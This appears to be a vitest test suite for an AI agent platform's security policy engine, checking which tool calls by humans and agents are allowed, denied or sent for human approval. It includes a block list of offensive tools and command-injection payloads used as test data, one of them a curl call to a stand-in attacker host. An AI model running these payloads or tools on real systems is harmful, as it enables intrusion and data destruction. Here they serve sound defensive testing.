import { describe, expect, it } from 'vitest';
import { evaluateGenXHumanGateDecision, evaluateGenXSecurityEvent, isGenXOffensiveTool } from './genxPolicy';
import { resolveTrustedActorType } from '../server/routes/auth';

const base = { agentId: 'agent-test', principal: 'user-test', toolName: 'system_diagnostics', action: 'READ' as const };

describe('Gen-X deterministic security enforcement', () => {
  it('derives actor type only from trusted app metadata', () => {
    expect(resolveTrustedActorType(undefined)).toBe('human');
    expect(resolveTrustedActorType({ actor_type: 'human' })).toBe('human');
    expect(resolveTrustedActorType({ actor_type: 'agent' })).toBe('agent');
    expect(resolveTrustedActorType({ actor_type: 'service' })).toBe('service');
    expect(resolveTrustedActorType({ actor_type: 'unknown' })).toBe('human');
  });
  it('allows human read-only diagnostics but requires an approved AgentRun for PA worker reads', () => {
    expect(evaluateGenXSecurityEvent(base).decision).toBe('ALLOW');
    for (const target of ['pa:runtime-diagnostics', 'pa:repository-status', 'pa:ai-inspector-audit-report']) {
      const request = { ...base, toolName: target === 'pa:repository-status' ? 'mcp_repository_status' : 'system_diagnostics', target, actorType: 'agent' as const };
      expect(evaluateGenXSecurityEvent(request))
        .toMatchObject({ decision: 'DENY', ruleId: 'GX-APPROVED-PA-READ-001' });
      expect(evaluateGenXSecurityEvent({ ...request, approvedAgentRun: true }))
        .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-READ-001' });
    }
  });
  it('allows the explicitly scoped MCP database-health read', () => {
    expect(evaluateGenXSecurityEvent({
      agentId: 'mcp-gateway', principal: 'verified-user-id',
      toolName: 'mcp_database_health', action: 'READ', target: 'mcp:database_health',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-READ-001' });
  });
  it('requires a revalidated approved AgentRun for agent diagnostics', () => {
    const agentDiagnostics = { ...base, actorType: 'agent' as const, target: 'pa:runtime-diagnostics' };
    expect(evaluateGenXSecurityEvent(agentDiagnostics))
      .toMatchObject({ decision: 'DENY', ruleId: 'GX-APPROVED-PA-READ-001' });
    expect(evaluateGenXSecurityEvent({ ...agentDiagnostics, approvedAgentRun: true }))
      .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-READ-001' });
    expect(evaluateGenXSecurityEvent({ ...agentDiagnostics, approvedAgentRun: true, target: 'secrets/provider-key' }))
      .toMatchObject({ decision: 'DENY', ruleId: 'GX-SECRETS-001' });
  });
  it.each(['nmap', 'sqlmap', 'metasploit', 'hydra', 'mimikatz', 'masscan'])('blocks offensive tool %s', (toolName) => {
    expect(isGenXOffensiveTool(toolName)).toBe(true);
    expect(evaluateGenXSecurityEvent({ ...base, toolName }).decision).toBe('DENY');
  });
  it('blocks command execution', () => {
    expect(evaluateGenXSecurityEvent({ ...base, toolName: 'execute_shell_command', action: 'EXECUTE' }).decision).toBe('DENY');
  });
  it('routes only the isolated development/staging test runner through human approval', () => {
    for (const environment of ['development', 'staging'] as const) {
      expect(evaluateGenXSecurityEvent({
        ...base, toolName: 'test_runner', action: 'EXECUTE', target: 'pa:isolated-test-suite',
        actorType: 'human', environment,
      })).toMatchObject({ decision: 'REQUIRE_APPROVAL', ruleId: 'GX-ISOLATED-TEST-APPROVAL-001' });
    }
    expect(evaluateGenXSecurityEvent({
      ...base, toolName: 'test_runner', action: 'EXECUTE', target: 'pa:isolated-test-suite',
      actorType: 'human', environment: 'production',
    })).toMatchObject({ decision: 'DENY', ruleId: 'GX-EXEC-001' });
    expect(evaluateGenXSecurityEvent({
      ...base, toolName: 'execute_shell_command', action: 'EXECUTE', target: 'pa:isolated-test-suite',
      actorType: 'human', environment: 'development',
    })).toMatchObject({ decision: 'DENY', ruleId: 'GX-EXEC-001' });
    expect(evaluateGenXSecurityEvent({
      ...base, toolName: 'test_runner', action: 'EXECUTE', target: 'pa:isolated-test-suite',
      command: 'npm test', actorType: 'human', environment: 'development',
    })).toMatchObject({ decision: 'DENY', ruleId: 'GX-EXEC-001' });
  });
  it('blocks credential access', () => {
    expect(evaluateGenXSecurityEvent({ ...base, action: 'CREDENTIAL_ACCESS', target: 'vault' }).decision).toBe('DENY');
    expect(evaluateGenXSecurityEvent({ ...base, action: 'CREDENTIAL_ACCESS' })).toMatchObject({
      decision: 'DENY', ruleId: 'GX-SECRETS-001',
    });
  });
  it('blocks reads of sensitive targets without blocking the owner lifecycle exception', () => {
    for (const target of ['secrets/provider-key', 'user.credentials', 'private_key.pem', '.env.production', 'password-reset-token']) {
      expect(evaluateGenXSecurityEvent({ ...base, action: 'READ', target })).toMatchObject({
        decision: 'DENY', ruleId: 'GX-SECRETS-001',
      });
    }
    expect(evaluateGenXSecurityEvent({
      ...base,
      agentId: 'ryanai-admin-console',
      principal: 'verified-owner-id',
      toolName: 'ryanai_account_lifecycle',
      target: 'auth.users/123e4567-e89b-42d3-a456-426614174000',
      action: 'CREATE',
      actorType: 'human',
      ownerAuthorized: true,
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-LIFECYCLE-REQUEST-001' });
  });
  it('allows only a verified owner to create a pending Self-Patch review request', () => {
    const request = {
      ...base,
      agentId: 'ryanai-api',
      principal: 'verified-owner-id',
      toolName: 'github_self_patch_approval_request',
      action: 'CREATE' as const,
      target: 'github-pr-review-request:42',
      actorType: 'human' as const,
      ownerAuthorized: true,
    };
    expect(evaluateGenXSecurityEvent(request)).toMatchObject({
      decision: 'ALLOW', ruleId: 'GX-SELF-PATCH-REQUEST-001',
    });
    expect(evaluateGenXSecurityEvent({ ...request, ownerAuthorized: false }))
      .toMatchObject({ decision: 'REQUIRE_APPROVAL' });
    expect(evaluateGenXSecurityEvent({ ...request, actorType: 'agent' }))
      .toMatchObject({ decision: 'REQUIRE_APPROVAL' });
    expect(evaluateGenXSecurityEvent({ ...request, target: 'github-pr-review-request:0' }))
      .toMatchObject({ decision: 'REQUIRE_APPROVAL' });
  });
  it('keeps Self-Patch promotion approval-gated even with owner confirmation', () => {
    const promotion = {
      agentId: 'ryanai-self-patch',
      principal: 'verified-owner-id',
      toolName: 'github_self_patch_promotion',
      action: 'UPDATE' as const,
      target: 'ganyanentsiyeni-rgb/RYANAI-Automous-Reasioning-Plat-main#42@' + 'a'.repeat(40),
      actorType: 'human' as const,
      ownerAuthorized: true,
      ownerConfirmed: true,
    };
    expect(evaluateGenXSecurityEvent(promotion)).toMatchObject({
      decision: 'REQUIRE_APPROVAL',
      ruleId: 'GX-SELF-PATCH-PROMOTION-001',
      severity: 'CRITICAL',
    });
    expect(evaluateGenXSecurityEvent({ ...promotion, target: 'another/repository#42@' + 'b'.repeat(40) }))
      .toMatchObject({ decision: 'REQUIRE_APPROVAL', ruleId: 'GX-SELF-PATCH-PROMOTION-001' });
  });

  it('requires approval for network and write actions', () => {
    expect(evaluateGenXSecurityEvent({ ...base, action: 'NETWORK' }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...base, action: 'UPDATE' }).decision).toBe('REQUIRE_APPROVAL');
  });
  it('blocks autonomous production deletion', () => {
    expect(evaluateGenXSecurityEvent({ ...base, action: 'DELETE', environment: 'production' }).decision).toBe('DENY');
  });

  it("allows verified human deletion of the user's own Memory Vault record in production only", () => {
    expect(evaluateGenXSecurityEvent({
      ...base, agentId: 'ryanai-api', toolName: 'api_user_memory',
      principal: 'verified-user-id', target: 'self', action: 'DELETE',
      environment: 'production', actorType: 'human',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-HUMAN-MEMORY-001' });

    expect(evaluateGenXSecurityEvent({
      ...base, toolName: 'agent_memory_delete', action: 'DELETE',
      environment: 'production', actorType: 'agent',
    })).toMatchObject({ decision: 'DENY', ruleId: 'GX-PROD-DELETE-001' });
  });

  it('denies unknown tools by default', () => {
    expect(evaluateGenXSecurityEvent({ ...base, toolName: 'unknown_future_tool' }).decision).toBe('REQUIRE_APPROVAL');
  });
  it('denies command-control payloads even when passed to an allowlisted read-only tool', () => {
    for (const target of ['report; cat /etc/passwd', '$(curl https://attacker.invalid)', 'safe\nrm -rf /']) {
      const result = evaluateGenXSecurityEvent({ ...base, toolName: 'read_workspace_file', target });
      expect(result.decision).toBe('DENY');
      expect(result.ruleId).toBe('GX-INJECTION-001');
    }
  });
  it('allows the public procurement data tool for reads only', () => {
    const procurement = { ...base, toolName: 'za_public_procurement_data' };
    expect(evaluateGenXSecurityEvent({ ...procurement, target: 'official-public-source-discovery' }).decision).toBe('ALLOW');
    expect(evaluateGenXSecurityEvent({ ...procurement, action: 'EXECUTE' }).decision).toBe('DENY');
    expect(evaluateGenXSecurityEvent({ ...procurement, action: 'NETWORK' }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...procurement, action: 'CREDENTIAL_ACCESS' }).decision).toBe('DENY');
    expect(evaluateGenXSecurityEvent({ ...procurement, target: 'https://ocds-api.etenders.gov.za/vault' }).decision).toBe('DENY');
  });
  it('allows verified human actions only on their own Memory Vault records', () => {
    for (const action of ['READ', 'CREATE', 'UPDATE', 'DELETE'] as const) {
      expect(evaluateGenXSecurityEvent({
        ...base, agentId: 'ryanai-api', toolName: 'api_user_memory',
        principal: 'verified-user-id', target: 'self', action, actorType: 'human',
      })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-HUMAN-MEMORY-001' });
    }
    expect(evaluateGenXSecurityEvent({
      ...base, agentId: 'agent', toolName: 'api_user_memory',
      principal: 'verified-user-id', target: 'self', action: 'DELETE', actorType: 'agent',
    }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({
      ...base, agentId: 'ryanai-api', toolName: 'api_user_memory',
      principal: 'verified-user-id', target: 'another-user', action: 'READ', actorType: 'human',
    }).decision).toBe('REQUIRE_APPROVAL');
  });

  it('separates owner-bound provider reads from HumanGate-gated calendar writes', () => {
    const read = {
      ...base, agentId: 'ryanai-api', principal: 'verified-user-id',
      toolName: 'plugin_provider_read', action: 'NETWORK' as const,
      target: 'plugin-provider:google-calendar:events.read',
      actorType: 'human' as const, ownerAuthorized: true,
    };
    expect(evaluateGenXSecurityEvent(read))
      .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-READ-001' });
    expect(evaluateGenXSecurityEvent({
      ...read, target: 'plugin-provider:gmail:messages.read',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-READ-001' });
    expect(evaluateGenXSecurityEvent({
      ...read, target: 'plugin-provider:notion:provider.health',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-READ-001' });
    expect(evaluateGenXSecurityEvent({
      ...read, target: 'plugin-provider:notion:pages.read',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-READ-001' });
    for (const denied of [
      { ...read, actorType: 'agent' as const },
      { ...read, ownerAuthorized: false },
      { ...read, target: 'plugin-provider:cloudflare:deployments.write' },
      { ...read, target: 'plugin-provider:google-calendar:events.write' },
      { ...read, toolName: 'unknown_plugin_tool' },
      { ...read, action: 'UPDATE' as const },
    ]) {
      expect(evaluateGenXSecurityEvent(denied).decision).not.toBe('ALLOW');
    }
    const write = {
      ...base, agentId: 'ryanai-api', principal: 'verified-user-id',
      toolName: 'plugin_provider_write', action: 'CREATE' as const,
      target: 'plugin-provider:google-calendar:events.write',
      actorType: 'human' as const, ownerAuthorized: true,
    };
    expect(evaluateGenXSecurityEvent(write))
      .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({ ...write, action: 'UPDATE' }))
      .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({ ...write, actorType: 'agent' }).decision).not.toBe('ALLOW');
    expect(evaluateGenXSecurityEvent({ ...write, ownerAuthorized: false }).decision).not.toBe('ALLOW');
    expect(evaluateGenXSecurityEvent({ ...write, target: 'plugin-provider:slack:messages.delete' }).decision).not.toBe('ALLOW');
    expect(evaluateGenXSecurityEvent({
      ...write, target: 'plugin-provider:gmail:messages.draft',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({
      ...write, target: 'plugin-provider:gmail:messages.send',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({
      ...write, target: 'plugin-provider:github:pull_requests.write',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({
      ...write, target: 'plugin-provider:slack:messages.post',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({
      ...write, target: 'plugin-provider:asana:tasks.write',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({
      ...write, target: 'plugin-provider:linear:issues.write',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
    expect(evaluateGenXSecurityEvent({
      ...write, target: 'plugin-provider:notion:pages.write',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-PLUGIN-WRITE-001' });
  });

  it('allows only the explicitly user-initiated configured reasoning network action', () => {
    expect(evaluateGenXSecurityEvent({
      ...base, agentId: 'ryanai-api', toolName: 'api_reasoning_request',
      principal: 'verified-user-id', target: 'configured-approved-provider',
      action: 'NETWORK', actorType: 'human',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-HUMAN-REASONING-001' });
    expect(evaluateGenXSecurityEvent({
      ...base, agentId: 'ryanai-api', toolName: 'api_reasoning_request',
      principal: 'verified-user-id', target: 'https://arbitrary.example.test',
      action: 'NETWORK', actorType: 'human',
    }).decision).toBe('REQUIRE_APPROVAL');
  });

  it('allows owner-guarded lifecycle request records but not unconfirmed transitions', () => {
    const lifecycle = {
      ...base,
      agentId: 'ryanai-admin-console',
      principal: 'verified-owner-id',
      toolName: 'ryanai_account_lifecycle',
      target: 'auth.users/123e4567-e89b-42d3-a456-426614174000',
      actorType: 'human' as const,
      ownerAuthorized: true,
    };
    expect(evaluateGenXSecurityEvent({ ...lifecycle, action: 'CREATE' }))
      .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-LIFECYCLE-REQUEST-001' });
    expect(evaluateGenXSecurityEvent({ ...lifecycle, action: 'UPDATE' }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...lifecycle, action: 'UPDATE', ownerConfirmed: true }))
      .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-OWNER-LIFECYCLE-CONFIRM-001' });
    expect(evaluateGenXSecurityEvent({ ...lifecycle, action: 'UPDATE', ownerConfirmed: true, ownerAuthorized: false }).decision)
      .toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...lifecycle, action: 'UPDATE', ownerConfirmed: true, actorType: 'agent' }).decision)
      .toBe('REQUIRE_APPROVAL');
  });

  it('allows PA internal Comms creation only from a verified owner route or a live approved AgentRun', () => {
    const request = {
      agentId: 'ryanai-pa', principal: 'owner-user',
      toolName: 'comms_internal_task_create', action: 'CREATE' as const,
      target: 'pa:internal-comms-task',
    };
    expect(evaluateGenXSecurityEvent({
      ...request, actorType: 'human', ownerAuthorized: true,
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-PA-INTERNAL-COMMS-001' });
    expect(evaluateGenXSecurityEvent({
      ...request, actorType: 'agent', approvedAgentRun: true,
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-PA-INTERNAL-COMMS-001' });
    expect(evaluateGenXSecurityEvent({
      ...request, actorType: 'agent', ownerAuthorized: true,
    })).not.toMatchObject({ decision: 'ALLOW' });
    expect(evaluateGenXSecurityEvent({
      ...request, actorType: 'agent',
    })).not.toMatchObject({ decision: 'ALLOW' });
    expect(evaluateGenXSecurityEvent({
      ...request, actorType: 'human', ownerAuthorized: false,
    })).not.toMatchObject({ decision: 'ALLOW' });
    expect(evaluateGenXSecurityEvent({
      ...request, actorType: 'agent', approvedAgentRun: true, target: 'pa:external-comms-dispatch',
    })).not.toMatchObject({ decision: 'ALLOW' });
  });

  it('keeps Push Deploy dispatch human-owner-only; an approved AgentRun cannot impersonate the owner route', () => {
    const request = {
      agentId: 'ryanai-pa', principal: 'owner-user',
      toolName: 'github_workflow_dispatch', action: 'CREATE' as const,
      target: 'pa:push-deploy:main', ownerAuthorized: true, ownerConfirmed: true,
    };
    expect(evaluateGenXSecurityEvent({ ...request, actorType: 'human' }))
      .toMatchObject({ decision: 'ALLOW', ruleId: 'GX-PA-PUSH-DEPLOY-001' });
    expect(evaluateGenXSecurityEvent({ ...request, actorType: 'agent', approvedAgentRun: true }))
      .not.toMatchObject({ decision: 'ALLOW' });
    expect(evaluateGenXSecurityEvent({ ...request, actorType: 'agent', approvedAgentRun: true, ownerAuthorized: false }))
      .not.toMatchObject({ decision: 'ALLOW' });
  });

  it('requires both an approved AgentRun and request-specific owner confirmation for agent memory writes', () => {
    const write = {
      agentId: 'ryanai-agent-worker', principal: 'owner-user',
      toolName: 'ryanai_agent_memory', action: 'CREATE' as const,
      target: 'self', actorType: 'agent' as const,
      approvedAgentRun: true, ownerConfirmed: true,
    };
    expect(evaluateGenXSecurityEvent(write)).toMatchObject({
      decision: 'ALLOW', ruleId: 'GX-AGENT-MEMORY-WRITE-001',
    });
    expect(evaluateGenXSecurityEvent({ ...write, action: 'UPDATE' })).toMatchObject({
      decision: 'ALLOW', ruleId: 'GX-AGENT-MEMORY-WRITE-001',
    });
    expect(evaluateGenXSecurityEvent({ ...write, ownerConfirmed: false }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...write, approvedAgentRun: false }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...write, actorType: 'human' }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...write, target: 'another-user' }).decision).toBe('REQUIRE_APPROVAL');
    expect(evaluateGenXSecurityEvent({ ...write, action: 'DELETE' }).decision).toBe('REQUIRE_APPROVAL');
  });

  it('allows approved owner-bound AgentRuns to use only the configured reasoning provider', () => {
    expect(evaluateGenXSecurityEvent({
      agentId: 'ryanai-agent-worker', principal: 'owner-user',
      toolName: 'api_agent_reasoning_request', action: 'NETWORK',
      target: 'configured-approved-provider', actorType: 'agent',
      approvedAgentRun: true, environment: 'staging',
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-APPROVED-AGENT-REASONING-001' });
  });

  it('denies agent reasoning without trusted owner-bound approval context', () => {
    expect(evaluateGenXSecurityEvent({
      agentId: 'ryanai-agent-worker', principal: 'owner-user',
      toolName: 'api_agent_reasoning_request', action: 'NETWORK',
      target: 'configured-approved-provider', actorType: 'agent',
    })).toMatchObject({ decision: 'REQUIRE_APPROVAL' });
  });


  it('enforces independent HumanGate reviewer assignment, review, and owner approval', () => {
    const ownerUserId = 'owner-user';
    const reviewerUserId = 'reviewer-user';
    expect(evaluateGenXHumanGateDecision({
      phase: 'assign_reviewer', actorType: 'human', actorUserId: ownerUserId,
      ownerUserId, reviewerUserId,
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-HUMAN-GATE-ASSIGN-001' });
    expect(evaluateGenXHumanGateDecision({
      phase: 'review', actorType: 'human', actorUserId: reviewerUserId,
      ownerUserId, reviewerUserId,
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-HUMAN-GATE-REVIEW-001' });
    expect(evaluateGenXHumanGateDecision({
      phase: 'approval', actorType: 'human', actorUserId: ownerUserId,
      ownerUserId, reviewerUserId,
    })).toMatchObject({ decision: 'ALLOW', ruleId: 'GX-HUMAN-GATE-APPROVAL-001' });
    for (const denied of [
      { phase: 'review' as const, actorType: 'human' as const, actorUserId: ownerUserId, ownerUserId, reviewerUserId },
      { phase: 'approval' as const, actorType: 'human' as const, actorUserId: reviewerUserId, ownerUserId, reviewerUserId },
      { phase: 'review' as const, actorType: 'agent' as const, actorUserId: reviewerUserId, ownerUserId, reviewerUserId },
      { phase: 'assign_reviewer' as const, actorType: 'human' as const, actorUserId: ownerUserId, ownerUserId, reviewerUserId: ownerUserId },
    ]) {
      expect(evaluateGenXHumanGateDecision(denied).decision).toBe('DENY');
    }
  });
});
